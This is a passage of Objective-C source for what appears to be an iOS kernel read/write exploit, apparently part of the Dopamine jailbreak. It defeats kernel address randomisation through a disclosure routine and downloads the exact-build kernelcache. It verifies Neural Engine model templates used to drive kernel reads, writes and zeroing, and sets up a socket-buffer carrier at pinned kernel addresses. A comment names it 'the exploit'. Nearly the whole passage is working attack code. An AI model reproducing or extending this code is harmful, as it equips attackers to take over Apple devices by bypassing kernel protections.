    // This covers the exact-write scratch and the later socket bootstrap.
    BOOL _bootstrapBufferedLogging;
    // One disposable Unix receive queue holds an app-owned message header.
    // Its physical-aperture alias stays valid while the 16 KiB page is
    // locked. The two descriptors, page, and saved 48-byte queue prefix
    // belong to this KRW session and are released together at deinit.
    int _socketCarrierFDs[2];
    void *_socketCarrierPage;
    uint64_t _socketCarrierAlias;
    uint64_t _socketCarrierSocket;
    uint64_t _socketCarrierSavedQueue[6];
    BOOL _socketCarrierActive;
    BOOL _socketCarrierQueueRestored;
    BOOL _socketCarrierANEStopped;
    BOOL _socketCarrierFaulted;
    uint64_t _socketCarrierReadCalls;
    uint64_t _socketCarrierWriteCalls;
}
@property(nonatomic, readwrite) uint64_t slide;
@property(nonatomic, readwrite) uint64_t runtimeKernelBase;
@property(nonatomic, readwrite) uint64_t scratchAddress;
@property(nonatomic, readwrite, getter=isReady) BOOL ready;
@property(nonatomic, readwrite, getter=isStaged) BOOL staged;
@property(nonatomic, readwrite, copy) NSString *lastError;
@property(nonatomic, readonly) uint64_t capabilities;
@property(nonatomic, readonly, copy) NSString *profileIdentifier;
- (void)recordAPIEvent:(NSString *)line;
- (void)emit:(NSString *)line;
- (BOOL)flushTranscriptDurably;
- (BOOL)teardownWithError:(NSError **)error;
- (BOOL)cleanReadAtAddress:(uint64_t)address
                    output:(void *)output
                      size:(size_t)size
                     error:(NSError **)error;
- (BOOL)beginBulkReadSessionWithError:(NSError **)error;
- (BOOL)setBulkReadDataPointer:(uint64_t)value
                    forceExact:(BOOL)forceExact
                         phase:(NSString *)phase
                         error:(NSError **)error;
- (BOOL)copyBulkReadAcknowledgedPointer:(uint64_t *)value
                                  error:(NSError **)error;
- (BOOL)waitForBulkReadDataPointer:(uint64_t)value
                             phase:(NSString *)phase
                             error:(NSError **)error;
- (BOOL)waitForBulkReadValue:(uint64_t)value
                   atAddress:(uint64_t)address
                       phase:(NSString *)phase
                       error:(NSError **)error;
- (void)releaseObservedLoadResult:(nullable KRWModelLoadResult *)result
                            phase:(NSString *)phase;
- (BOOL)bulkReadAtAddress:(uint64_t)address
                   output:(void *)output
                     size:(size_t)size
                    error:(NSError **)error;
- (BOOL)observedWrite64AtAddress:(uint64_t)address
                           value:(uint64_t)value
                           error:(NSError **)error;
- (BOOL)observedWriteBufferAtAddress:(uint64_t)address
                               input:(const void *)input
                                size:(size_t)size
                               error:(NSError **)error;
- (BOOL)runBulkProbeWithError:(NSError **)error;
- (BOOL)endBulkReadSessionWithError:(NSError **)error;
- (BOOL)performBulkReadSessionTeardownWithError:(NSError **)error;
- (BOOL)isBulkReadSessionActive;
- (BOOL)cleanWriteAtAddress:(uint64_t)address
                      input:(const void *)input
                       size:(size_t)size
                      error:(NSError **)error;
- (BOOL)publicReadAtAddress:(uint64_t)address
                     output:(void *)output
                       size:(size_t)size
                      error:(NSError **)error;
- (BOOL)publicWriteAtAddress:(uint64_t)address
                       input:(const void *)input
                        size:(size_t)size
                       error:(NSError **)error;
- (BOOL)zero64AtAddress:(uint64_t)address
             loadResult:(KRWModelLoadResult * _Nullable * _Nullable)loadResult
                  error:(NSError **)error;
- (BOOL)acceptsCompletedModelLoad:(KRWModelLoadResult *)result;
- (BOOL)bootstrapWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                            error:(NSError **)error;
- (BOOL)bootstrapWrite64AtAddress:(uint64_t)address
                            value:(uint64_t)value
                   zeroLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)zeroLoadResult
                    maxLoadResult:(KRWModelLoadResult * _Nullable * _Nullable)maxLoadResult
                            error:(NSError **)error;
- (BOOL)write64MaxAtAddress:(uint64_t)address
                       value:(uint64_t)value
                  loadResult:(KRWModelLoadResult * _Nullable * _Nullable)loadResult
                       error:(NSError **)error;
- (BOOL)bootstrapRead64AtAddress:(uint64_t)address
                            value:(uint64_t *)value
                            error:(NSError **)error;
- (BOOL)prepareExactWriteScratchFromIndex:(NSUInteger)startIndex
                                    error:(NSError **)error;
- (BOOL)write64ExactAtAddress:(uint64_t)address
                         value:(uint64_t)value
                         error:(NSError **)error;
- (BOOL)runProofWithError:(NSError **)error;
- (BOOL)runSocketMbufProbeKeepingCarrier:(BOOL)keepCarrier
                                  error:(NSError **)error;
@end

static void KSLideLogToContext(void *opaque, const char *message) {
    if (!opaque || !message || !*message) return;
    @autoreleasepool {
        KRWContext *context = (__bridge KRWContext *)opaque;
        NSString *text = [NSString stringWithUTF8String:message];
        if (!text.length) return;
        for (NSString *line in [text componentsSeparatedByCharactersInSet:
                NSCharacterSet.newlineCharacterSet]) {
            NSString *trimmed = [line stringByTrimmingCharactersInSet:
                NSCharacterSet.whitespaceAndNewlineCharacterSet];
            if (trimmed.length) {
                [context emit:[@"KASLR DISCLOSURE "
                    stringByAppendingString:trimmed]];
            }
        }
    }
}

@implementation KRWContext

#pragma mark - Lifecycle and profile

- (instancetype)initWithLogger:(krw_log_block_t)logger {
    self = [super init];
    if (self) {
        _logger = [logger copy];
        _transcript = [NSMutableArray array];
        _socketCarrierFDs[0] = -1;
        _socketCarrierFDs[1] = -1;
        _transport = [KRWTransport new];
        _lastError = @"";
        _runID = NSUUID.UUID.UUIDString;
        _maxWriteValueSlotMask = 1;
        _h18ZeroDescriptorTypes[0] = 1;
        _h18ZeroDescriptorTypes[1] = 1;
        _kaslrOnly = [NSProcessInfo.processInfo.arguments
            containsObject:@"--kaslr-only"];
        _suppressLogging = NO;
        if (!_kaslrOnly) {
            DurableResetFile(self.reportURL);
            DurableResetFile([self relayArtifactURL:@"krw-relay-before.bin"]);
            DurableResetFile([self relayArtifactURL:@"krw-relay-after.bin"]);
            DurableResetFile([self relayArtifactURL:@"krw-relay-restored.bin"]);
            DurableResetFile([self relayArtifactURL:@"krw-exact6-before.bin"]);
            DurableResetFile([self relayArtifactURL:@"krw-exact6-after.bin"]);
            DurableResetFile([self relayArtifactURL:@"krw-exact6-restored.bin"]);
            [self emit:[NSString stringWithFormat:@"SESSION_START id=%@", _runID]];
        }
    }
    return self;
}

- (uint64_t)capabilities {
    return _profile ? _profile->capabilities : 0;
}

- (NSString *)profileIdentifier {
    return _profile ? [NSString stringWithUTF8String:_profile->identifier] : @"";
}

- (size_t)bulkReadWindowSize {
    return _profile ?
        (size_t)_profile->bulkReadCount * sizeof(uint32_t) : 0;
}

- (uint64_t)reversibleScratchBase {
    uint64_t base = 0;
    uint64_t scratchEnd = 0;
    uint64_t reservedEnd = 0;
    if (!_profile || self.scratchAddress == 0 ||
        __builtin_add_overflow(self.scratchAddress,
                               kKernelDataProofOffset, &base) ||
        __builtin_add_overflow(self.scratchAddress,
                               _profile->scratchSize, &scratchEnd) ||
        __builtin_add_overflow(base, kKernelDataProofSpan, &reservedEnd) ||
        reservedEnd > scratchEnd ||
        kReadEnvelopeOffset + sizeof(uint64_t) >
            kKernelDataProofOffset ||
        kKernelDataProofOffset + kKernelDataProofSpan >
            kExactBindSentinelVectorOffset) {
        return 0;
    }
    return base;
}

- (size_t)reversibleScratchSize {
    return self.reversibleScratchBase != 0 ? kKernelDataProofSpan : 0;
}

- (BOOL)prefersBulkProof {
    return UsesH12NativeReadCarrier(_profile);
}

- (NSURL *)reportURL {
    NSURL *documents = [[[NSFileManager defaultManager]
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask]
        firstObject];
    return [documents URLByAppendingPathComponent:@"krw-probe.txt"];
}

- (NSURL *)slideCacheURL {
    NSURL *documents = [[[NSFileManager defaultManager]
        URLsForDirectory:NSDocumentDirectory inDomains:NSUserDomainMask]
        firstObject];
    return [documents URLByAppendingPathComponent:@"krw-slide-cache.plist"];
}

- (NSURL *)kernelcacheCacheURL {
    NSURL *caches = [[[NSFileManager defaultManager]
        URLsForDirectory:NSCachesDirectory inDomains:NSUserDomainMask]
        firstObject];
    NSURL *directory = [caches URLByAppendingPathComponent:@"Kernelcaches"
                                               isDirectory:YES];
    [[NSFileManager defaultManager] createDirectoryAtURL:directory
                              withIntermediateDirectories:YES
                                               attributes:nil
                                                    error:nil];
    NSString *name = [NSString stringWithFormat:@"kernelcache.%@.im4p",
        KRWTargetProfileName(_profile)];
    return [directory URLByAppendingPathComponent:name];
}

- (NSString *)bundledKernelcachePath {
    NSArray<NSString *> *names = @[
        [NSString stringWithFormat:@"kernelcache.%@",
            KRWTargetProfileName(_profile)],
        @"kernelcache",
    ];
    for (NSString *name in names) {
        NSString *path = [NSBundle.mainBundle pathForResource:name ofType:nil];
        if (path.length) return path;
    }
    return nil;
}

- (BOOL)downloadKernelcacheToURL:(NSURL *)url
                         machine:(NSString *)machine
                           build:(NSString *)build {
    NSString *board = SysctlString("hw.target");
    if (!board.length) {
        [self emit:@"KASLR KERNELCACHE download unavailable: hw.target is hidden"];
        return NO;
    }
    NSString *os = [machine.lowercaseString hasPrefix:@"ipad"] ?
        @"iPadOS" : @"iOS";
    [self emit:[NSString stringWithFormat:
        @"KASLR KERNELCACHE downloading exact %@/%@ image (board=%@)",
        machine, build, board]];
    [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
    BOOL downloaded = grab_kernelcache_for(os, build, machine, board, url.path);
    NSNumber *size = nil;
    [url getResourceValue:&size forKey:NSURLFileSizeKey error:nil];
    if (!downloaded || size.unsignedLongLongValue < (1ULL << 20)) {
        [[NSFileManager defaultManager] removeItemAtURL:url error:nil];
        [self emit:@"KASLR KERNELCACHE download failed"];
        return NO;
    }
    [url setResourceValue:@YES forKey:NSURLIsExcludedFromBackupKey error:nil];
    [self emit:[NSString stringWithFormat:
        @"KASLR KERNELCACHE downloaded %llu bytes path=%@",
        size.unsignedLongLongValue, url.path]];
    return YES;
}

- (NSURL *)relayArtifactURL:(NSString *)name {
    return [self.reportURL.URLByDeletingLastPathComponent
        URLByAppendingPathComponent:name];
}

- (void)storeSlide:(uint64_t)slide
               base:(uint64_t)base
          imageSize:(uint64_t)imageSize
            machine:(NSString *)machine
              build:(NSString *)build
            binding:(NSDictionary<NSString *, id> *)binding {
    if (!binding.count) {
        [self emit:@"KASLR CACHE STORE skipped: no stable boot binding"];
        return;
    }
    NSMutableDictionary<NSString *, id> *record = [@{
        @"schema": @1,
        @"machine": machine,
        @"build": build,
        @"profile": KRWTargetProfileName(_profile),
        @"static_base": @(_profile->staticKernelBase),
        @"slide": @(slide),
        @"runtime_base": @(base),
        @"image_size": @(imageSize),
    } mutableCopy];
    [record addEntriesFromDictionary:binding];
    NSURL *url = self.slideCacheURL;
    NSData *plist = [NSPropertyListSerialization
        dataWithPropertyList:record
                      format:NSPropertyListBinaryFormat_v1_0
                     options:0
                       error:nil];
    BOOL durable = plist && DurableWriteData(url, plist);
    [self emit:[NSString stringWithFormat:
        @"KASLR CACHE STORE %@ path=%@", durable ? @"PASS" : @"FAIL", url.path]];
}

- (void)setSuppressLogging:(BOOL)suppress {
    _suppressLogging = suppress;
}

- (void)emit:(NSString *)line {
    if (_suppressLogging) return;
    NSString *entry = [NSString stringWithFormat:@"%@  %@",
        Timestamp(), line ?: @""];
    [_transcript addObject:entry];
    if (_logger) _logger(line ?: @"");
    if (!_bulkReadBufferedLogging && !_bootstrapBufferedLogging) {
        DurableAppendLine(self.reportURL,
                          [entry stringByAppendingString:@"\n"]);
    }
}

- (BOOL)flushTranscriptDurably {
    NSString *text = [[_transcript componentsJoinedByString:@"\n"]
        stringByAppendingString:@"\n"];
    NSData *data = [text dataUsingEncoding:NSUTF8StringEncoding];
    return data && DurableWriteData(self.reportURL, data);
}

- (void)recordAPIEvent:(NSString *)line {
    [self emit:line];
}

- (BOOL)fail:(NSString *)message code:(NSInteger)code error:(NSError **)error {
    self.lastError = message ?: @"unknown failure";
    [self emit:[NSString stringWithFormat:@"FAIL id=%@ %@", _runID,
        self.lastError]];
    if (_bulkReadBufferedLogging) {
        _bulkReadBufferedLogging = NO;
        [_transport endBufferedJournal];
        [self flushTranscriptDurably];
    }
    if (_bootstrapBufferedLogging) {
        _bootstrapBufferedLogging = NO;
        [_transport endBatchedJournal];
        [self flushTranscriptDurably];
    }
    if (error) {
        *error = [NSError errorWithDomain:KRWErrorDomain code:code
            userInfo:@{NSLocalizedDescriptionKey: self.lastError}];
    }
    return NO;
}

- (NSData *)templateNamed:(NSString *)name
                    length:(NSUInteger)length
                       sha:(NSString *)expectedSHA
                     error:(NSError **)error {
    // Standalone builds keep the templates in the main bundle; the Dopamine
    // framework keeps them next to its binary, so probe the class bundle
    // first and fall back to the main bundle.
    NSURL *url = [[NSBundle bundleForClass:self.class]
        URLForResource:name withExtension:@"hwx"];
    if (!url) url = [NSBundle.mainBundle URLForResource:name withExtension:@"hwx"];
    NSData *data = url ? [NSData dataWithContentsOfURL:url] : nil;
    if (!data || data.length != length || ![SHA256(data) isEqualToString:expectedSHA]) {
        [self fail:[NSString stringWithFormat:@"template %@ identity mismatch", name]
              code:10 error:error];
        return nil;
    }
    uint32_t sourceSubtype = Read32(data, 8);
    BOOL retargetableH18Seed =
        sourceSubtype == 11 && [name isEqualToString:@"zero_h18_template"];
    if (Read32(data, 0) != 0xbeefface || Read32(data, 4) != 0x80 ||
        !_profile->hwxCPUSubtype ||
        (sourceSubtype != 7 && sourceSubtype != _profile->hwxCPUSubtype &&
         !retargetableH18Seed)) {
        [self fail:[NSString stringWithFormat:@"template %@ header mismatch", name]
              code:10 error:error];
        return nil;
    }
    if (sourceSubtype != _profile->hwxCPUSubtype) {
        NSMutableData *retargeted = [data mutableCopy];
        if (!Write32(retargeted, 8, _profile->hwxCPUSubtype)) {
            [self fail:[NSString stringWithFormat:
                @"template %@ architecture retarget failed", name]
                  code:10 error:error];
            return nil;
        }
        data = retargeted;
    }
    return data;
}

- (BOOL)loadTemplates:(NSError **)error {
    if (!_profile) return [self fail:@"target profile is not selected"
                                code:10 error:error];
    if (_readTemplate && _writeTemplate && _exactWriteTemplate &&
        _zeroTemplate && _zeroMapLayoutReady &&
        ((UsesH12NativeReadCarrier(_profile) &&
          _nativeReadLayoutReady) ||
         (!UsesH12NativeReadCarrier(_profile) &&
          _genericReadLayoutReady))) return YES;
    _readTemplate = [self templateNamed:@(_profile->readTemplate)
                                 length:_profile->readTemplateSize
                                    sha:@(_profile->readTemplateSHA256)
                                  error:error];
    if (!_readTemplate) return NO;
    _writeTemplate = [self templateNamed:@(_profile->writeTemplate)
                                  length:_profile->writeTemplateSize
                                     sha:@(_profile->writeTemplateSHA256)
                                   error:error];
    if (!_writeTemplate) return NO;
    // One persistent model buffer for every 80 KiB write: allocating a fresh
    // copy per write is the hot path where the exploit's own churn trips
    // libmalloc (free-block corruption) once the heap is damaged.  The
    // transport writes the buffer to a file synchronously, so reuse is safe.
    if (_writeModelScratch == nil) {
        _writeModelScratch = [_writeTemplate mutableCopy];
        if (_writeModelScratch == nil) {
            return [self fail:@"write model scratch allocation failed"
                         code:26 error:error];
        }
    }
    _exactWriteTemplate = [self templateNamed:@(_profile->exactWriteTemplate)
                                       length:_profile->exactWriteTemplateSize
                                          sha:@(_profile->exactWriteTemplateSHA256)
                                        error:error];
    if (!_exactWriteTemplate) return NO;
    _zeroTemplate = [self templateNamed:@(_profile->zeroTemplate)
                                 length:_profile->zeroTemplateSize
                                    sha:@(_profile->zeroTemplateSHA256)
                                  error:error];
    if (!_zeroTemplate) return NO;
    NSString *layoutError = nil;
    if (UsesH12NativeReadCarrier(_profile)) {
        const uint32_t requiredPlanes[KRWHWXNativeReadMapCount] = {
            _profile->readSinkLowPlane, 251,
            _profile->readSinkHighPlane, 252,
        };
        if (!KRWHWXResolveNativeReadLayout(
                _readTemplate, requiredPlanes, &_nativeReadLayout,
                &layoutError)) {
            return [self fail:[NSString stringWithFormat:
                @"native read HWX layout rejected: %@",
                layoutError ?: @"unknown layout failure"]
                             code:10 error:error];
        }
        _nativeReadLayoutReady = YES;
        memset(&_genericReadLayout, 0, sizeof(_genericReadLayout));
        _genericReadLayoutReady = NO;
        [self emit:[NSString stringWithFormat:
            @"HWX_LAYOUT native_read maps=0x%lx,0x%lx,0x%lx,0x%lx common_index=%lu capacity=%lu",
            (unsigned long)_nativeReadLayout.mapFileOffsets[0],
            (unsigned long)_nativeReadLayout.mapFileOffsets[1],
            (unsigned long)_nativeReadLayout.mapFileOffsets[2],
            (unsigned long)_nativeReadLayout.mapFileOffsets[3],
            (unsigned long)_nativeReadLayout.commonInputIndex,
            (unsigned long)_nativeReadLayout.vectorCapacityRecords]];
    } else {
        memset(&_nativeReadLayout, 0, sizeof(_nativeReadLayout));
        _nativeReadLayoutReady = NO;
        const uint32_t requiredPlanes[KRWHWXGenericReadPlaneCount] = {
            _profile->readSinkLowPlane, _profile->readSinkHighPlane,
            251, 252,
        };
        if (!KRWHWXResolveGenericReadLayout(
                _readTemplate, requiredPlanes, &_genericReadLayout,
                &layoutError)) {
            return [self fail:[NSString stringWithFormat:
                @"generic read HWX layout rejected: %@",
                layoutError ?: @"unknown layout failure"]
                             code:10 error:error];
        }
        _genericReadLayoutReady = YES;
        [self emit:[NSString stringWithFormat:
            @"HWX_LAYOUT generic_read promoted=0x%lx,0x%lx common=0x%lx,0x%lx symbol=%u common_index=%lu capacity=%lu source_run=%lu",
            (unsigned long)_genericReadLayout.promotedMapFileOffsets[0],
            (unsigned long)_genericReadLayout.promotedMapFileOffsets[1],
            (unsigned long)_genericReadLayout.commonMapFileOffsets[0],
            (unsigned long)_genericReadLayout.commonMapFileOffsets[1],
            _genericReadLayout.commonSymbol,
            (unsigned long)_genericReadLayout.commonInputIndex,
            (unsigned long)_genericReadLayout.vectorCapacityRecords,
            (unsigned long)_genericReadLayout.sourceRunLength]];
    }
    layoutError = nil;
    if (!KRWHWXResolveZeroMapLayout(
            _zeroTemplate, _profile->zeroMapCount, &_zeroMapLayout,
            &layoutError)) {
        return [self fail:[NSString stringWithFormat:
            @"zero HWX layout rejected: %@",
            layoutError ?: @"unknown layout failure"]
                         code:10 error:error];
    }
    _zeroMapLayoutReady = YES;
    NSMutableArray<NSString *> *zeroPairs = [NSMutableArray array];
    for (NSUInteger index = 0; index < _zeroMapLayout.pairCount; ++index) {
        [zeroPairs addObject:[NSString stringWithFormat:@"0x%lx/0x%lx",
            (unsigned long)_zeroMapLayout.lowMapFileOffsets[index],
            (unsigned long)_zeroMapLayout.highMapFileOffsets[index]]];
    }
    [self emit:[NSString stringWithFormat:@"HWX_LAYOUT zero maps=%@",
        [zeroPairs componentsJoinedByString:@","]]];
    [self emit:[NSString stringWithFormat:
        @"templates verified (read/write_max/write_exact/zero64) hwx_subtype=%u",
        _profile->hwxCPUSubtype]];
    return YES;
}

- (BOOL)initializeWithError:(NSError **)error {
    if (self.ready) return YES;
    self.staged = NO;
    NSString *machine = SysctlString("hw.machine") ?: @"";
    NSString *build = SysctlString("kern.osversion") ?: @"";
    _profile = KRWTargetProfileFind(machine, build);
    if (!_profile) {
        return [self fail:[NSString stringWithFormat:
            @"unsupported exact target %@/%@", machine, build]
                         code:11 error:error];
    }
    [self emit:[NSString stringWithFormat:@"TARGET %@",
        KRWTargetProfileName(_profile)]];
    if (![self loadTemplates:error]) return NO;

    NSDictionary<NSString *, id> *binding = CurrentBootBinding();
    NSDictionary<NSString *, id> *cached =
        [NSDictionary dictionaryWithContentsOfURL:self.slideCacheURL];
    uint64_t slide = 0;
    uint64_t base = 0;
    uint64_t imageSize = 0;
    BOOL haveSlide = NO;
    if ([cached[@"schema"] unsignedIntValue] == 1 &&
        [cached[@"machine"] isEqualToString:machine] &&
        [cached[@"build"] isEqualToString:build] &&
        [cached[@"profile"] isEqualToString:KRWTargetProfileName(_profile)] &&
        [cached[@"static_base"] unsignedLongLongValue] ==
            _profile->staticKernelBase &&
        BootBindingMatches(cached, binding)) {
        slide = [cached[@"slide"] unsignedLongLongValue];
        base = [cached[@"runtime_base"] unsignedLongLongValue];
        imageSize = [cached[@"image_size"] unsignedLongLongValue];
        haveSlide = ValidSlideFields(_profile, slide, base, imageSize);
    }
    if (haveSlide) {
        [self emit:[NSString stringWithFormat:
            @"KASLR CACHE HIT slide=%@ base=%@", Hex64(slide), Hex64(base)]];
    } else {
        [self emit:@"KASLR CACHE MISS"];
        NSString *seedText =
            NSProcessInfo.processInfo.environment[@"KRW_SEED_SLIDE"];
        BOOL requireSeed = [NSProcessInfo.processInfo.environment[
            @"KRW_REQUIRE_SEED"] boolValue];
        uint64_t seedSlide = 0;
        uint64_t seedBase = 0;
        // A host-provided seed is accepted only under the stronger same-boot
        // session UUID binding; every other cache miss uses the disclosure.
        BOOL seedCanBind = binding[@"boot_session"] != nil;
        if (seedCanBind && ParseUInt64(seedText, &seedSlide) &&
            !__builtin_add_overflow(_profile->staticKernelBase, seedSlide,
                                    &seedBase) &&
            ValidSlideFields(_profile, seedSlide, seedBase,
                             _profile->imageSize)) {
            slide = seedSlide;
            base = seedBase;
            imageSize = _profile->imageSize;
            haveSlide = YES;
            [self emit:[NSString stringWithFormat:
                @"KASLR CACHE SEED accepted same-boot host slide=%@",
                Hex64(slide)]];
            [self storeSlide:slide base:base imageSize:imageSize
                     machine:machine build:build binding:binding];
        }
        if (!haveSlide && requireSeed) {
            return [self fail:
                @"required same-boot slide seed rejected; disclosure was not run"
                code:12 error:error];
        }
    }
    if (!haveSlide) {
        NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
        unsigned timeoutSeconds = 60;
        uint64_t parsedTimeout = 0;
        NSString *timeoutText = ArgumentValue(arguments, @"--kaslr-timeout=");
        if (ParseUInt64(timeoutText, &parsedTimeout) && parsedTimeout > 0) {
            timeoutSeconds = (unsigned)MIN(parsedTimeout, 600ULL);
        }

        NSString *kernelcachePath = self.bundledKernelcachePath;
        BOOL bundled = kernelcachePath.length != 0;
        NSURL *cacheURL = self.kernelcacheCacheURL;
        BOOL preexistingCache = !bundled &&
            [NSFileManager.defaultManager fileExistsAtPath:cacheURL.path];
        if (bundled) {
            [self emit:[NSString stringWithFormat:
                @"KASLR KERNELCACHE using bundled exact-build image path=%@",
                kernelcachePath]];
        }

        KSLideStatus status = KSLideStatusError;
        KSLideResult result = {0};
        NSString *writableDirectory =
            self.reportURL.URLByDeletingLastPathComponent.path;
        for (NSUInteger attempt = 0; attempt < 2; ++attempt) {
            if (!bundled) {
                if (![NSFileManager.defaultManager
                        fileExistsAtPath:cacheURL.path] &&
                    ![self downloadKernelcacheToURL:cacheURL
                                            machine:machine build:build]) {
                    return [self fail:
                        @"could not download the exact-build kernelcache"
                                     code:12 error:error];
                }
                kernelcachePath = cacheURL.path;
                [self emit:[NSString stringWithFormat:
                    @"KASLR KERNELCACHE cache %@ path=%@",
                    preexistingCache ? @"HIT" : @"READY", kernelcachePath]];
            }

            [self emit:[NSString stringWithFormat:
                @"KASLR DISCLOSURE starting (profile=%@, timeout=%us)",
                KRWTargetProfileName(_profile), timeoutSeconds]];
            _kaslrStartTicks = mach_absolute_time();
            status = kslide_resolve(kernelcachePath.fileSystemRepresentation,
                writableDirectory.fileSystemRepresentation,
                timeoutSeconds, KSLideLogToContext, (__bridge void *)self,
                &result);
            [self emit:[NSString stringWithFormat:
                @"KASLR DISCLOSURE result=%d total_ms=%llu reason=%s",
                status, ElapsedMilliseconds(_kaslrStartTicks),
                kslide_last_reason()]];
            if (status != KSLideStatusKernelcacheUnavailable || bundled ||
                !preexistingCache || attempt != 0) {
                break;
            }
            [self emit:@"KASLR KERNELCACHE cached image rejected; downloading a fresh copy"];
            [NSFileManager.defaultManager removeItemAtURL:cacheURL error:nil];
            preexistingCache = NO;
        }

        if (status != KSLideStatusPass) {
            return [self fail:[NSString stringWithFormat:
                @"KASLR disclosure did not pass: %s",
                kslide_last_reason()] code:12 error:error];
        }
        slide = result.slide;
        base = result.runtimeKernelBase;
        imageSize = _profile->imageSize;
        if (result.staticKernelBase != _profile->staticKernelBase) {
            return [self fail:@"KASLR kernelcache base does not match target profile"
                             code:13 error:error];
        }
        if (!ValidSlideFields(_profile, slide, base, imageSize)) {
            return [self fail:@"KASLR disclosure fields fail the target profile"
                             code:13 error:error];
        }
        [self storeSlide:slide base:base imageSize:imageSize machine:machine
                   build:build binding:binding];
        self.slide = slide;
        self.runtimeKernelBase = base;
        self.staged = NO;
        [self emit:[NSString stringWithFormat:
            @"KASLR RESOLVED slide=%@ base=%@; continuing into KRW setup",
            Hex64(slide), Hex64(base)]];
    }

    if (_kaslrOnly || gTerminusForceKASLROnly) {
        _suppressLogging = NO;
        self.slide = slide;
        self.runtimeKernelBase = base;
        self.staged = YES;
        [self emit:[NSString stringWithFormat:
            @"KASLR ONLY PASS slide=%@ base=%@",
            Hex64(slide), Hex64(base)]];
        return YES;
    }

    uint64_t scratch = 0;
    uint64_t ringRuntime = 0;
    uint64_t staticScratchEnd = 0;
    if (__builtin_add_overflow(_profile->traceRingBase, slide, &ringRuntime) ||
        __builtin_add_overflow(_profile->scratchBase, slide, &scratch) ||
        __builtin_add_overflow(_profile->scratchBase, _profile->scratchSize,
                               &staticScratchEnd) ||
        !IsCanonicalKernelAddress(scratch) || _profile->scratchSize < 0x3000) {
        return [self fail:@"scratch address overflow" code:14 error:error];
    }
    uint64_t staticTop = _profile->staticKernelBase + imageSize;
    if (_profile->traceRingBase < _profile->staticKernelBase ||
        _profile->traceRingBase + 0x18000 > staticTop ||
        _profile->scratchBase < _profile->staticKernelBase ||
        staticScratchEnd > staticTop) {
        return [self fail:@"pinned kernel addresses outside measured BootKC"
                         code:15 error:error];
    }

    NSError *transportError = nil;
    if (![_transport startWithError:&transportError]) {
        return [self fail:transportError.localizedDescription
                         code:16 error:error];
    }
    self.slide = slide;
    self.runtimeKernelBase = base;
    self.scratchAddress = scratch;
    self.ready = YES;
    uint64_t runtimeTop = 0;
    __builtin_add_overflow(base, imageSize, &runtimeTop);
    [self emit:[NSString stringWithFormat:
        @"KRW POINTERS static=%@ slide=%@ base=%@ top=%@ trace_ring=%@ scratch=%@",
        Hex64(_profile->staticKernelBase), Hex64(slide), Hex64(base),
        Hex64(runtimeTop), Hex64(ringRuntime), Hex64(scratch)]];
    BOOL zeroOnly = [NSProcessInfo.processInfo.environment[@"KRW_ZERO_ONLY"] boolValue] ||
        [NSProcessInfo.processInfo.arguments containsObject:@"--zero-only"];
    BOOL maxOnly = [NSProcessInfo.processInfo.environment[@"KRW_MAX_ONLY"] boolValue] ||
        [NSProcessInfo.processInfo.arguments containsObject:@"--max-only"];
    BOOL exactOnly =
        [NSProcessInfo.processInfo.arguments containsObject:@"--exact-only"];
    NSArray<NSString *> *arguments = NSProcessInfo.processInfo.arguments;
    _allowCompletedExactLoad =
        [arguments containsObject:@"--exact-loaded-probe"];
    BOOL bootstrapCountProbe =
        [arguments containsObject:@"--bootstrap-count-probe"];
    NSString *bootstrapValueArgument = ArgumentValue(
        arguments, @"--bootstrap-value-probe=");
    NSString *bootstrapValueSlotsArgument = ArgumentValue(
        arguments, @"--bootstrap-value-slots=");
    NSString *bootstrapValueOffsetArgument = ArgumentValue(
        arguments, @"--bootstrap-value-offset=");
    NSString *bootstrapZeroDescriptorTypeArgument = ArgumentValue(
        arguments, @"--bootstrap-zero-descriptor-type=");
    NSString *bootstrapZeroDescriptorTypesArgument = ArgumentValue(
        arguments, @"--bootstrap-zero-descriptor-types=");
    BOOL exactAccumulatorReadOnly =
        [arguments containsObject:@"--exact-accumulator-read-only"];
    NSString *diagnosticReadArgument = ArgumentValue(
        arguments, @"--diagnostic-read64=");
    _readPrimeOnly =
        [arguments containsObject:@"--bootstrap-read-prime-only"];
    BOOL relayRearmOnly =
        [arguments containsObject:@"--relay-rearm-only"];
    BOOL resumeExactScratch = exactOnly &&
        [arguments containsObject:@"--resume-exact"];
    NSString *partialResumeArgument = ArgumentValue(
        arguments, @"--resume-exact-from=");
    NSString *partialChunkArgument = ArgumentValue(
        arguments, @"--exact-chunk-limit=");
    uint64_t parsedInteger = 0;
    NSUInteger partialResumeIndex = 0;
    if (ParseUInt64(partialResumeArgument, &parsedInteger)) {
        partialResumeIndex = parsedInteger > NSUIntegerMax ? NSUIntegerMax :
            (NSUInteger)parsedInteger;
    }
    NSUInteger partialChunkLimit = 0;
    if (ParseUInt64(partialChunkArgument, &parsedInteger)) {
        partialChunkLimit = parsedInteger > NSUIntegerMax ? NSUIntegerMax :
            (NSUInteger)parsedInteger;
    }
    if (bootstrapZeroDescriptorTypeArgument.length != 0) {
        uint64_t descriptorType = 0;
        if (!ParseUInt64(bootstrapZeroDescriptorTypeArgument,
                         &descriptorType) ||
            descriptorType < 1 || descriptorType > 10) {
            self.ready = NO;
            return [self fail:@"invalid H18 zero descriptor type"
                             code:97 error:error];
        }
        _h18ZeroDescriptorTypes[0] = (NSUInteger)descriptorType;
        _h18ZeroDescriptorTypes[1] = (NSUInteger)descriptorType;
    }
    if (bootstrapZeroDescriptorTypesArgument.length != 0) {
        NSArray<NSString *> *parts =
            [bootstrapZeroDescriptorTypesArgument componentsSeparatedByString:@","];
        uint64_t first = 0;
        uint64_t second = 0;
        if (parts.count != 2 || !ParseUInt64(parts[0], &first) ||
            !ParseUInt64(parts[1], &second) || first < 1 || first > 10 ||
            second < 1 || second > 10) {
            self.ready = NO;
            return [self fail:@"invalid H18 zero descriptor type pair"
                             code:97 error:error];
        }
        _h18ZeroDescriptorTypes[0] = (NSUInteger)first;
        _h18ZeroDescriptorTypes[1] = (NSUInteger)second;
    }
    if (bootstrapZeroDescriptorTypeArgument.length != 0 ||
        bootstrapZeroDescriptorTypesArgument.length != 0) {
        [self emit:[NSString stringWithFormat:
            @"H18_ZERO_DIAGNOSTIC descriptor_types=%lu,%lu",
            (unsigned long)_h18ZeroDescriptorTypes[0],
            (unsigned long)_h18ZeroDescriptorTypes[1]]];
    }
    if (_readPrimeOnly && !bootstrapCountProbe &&
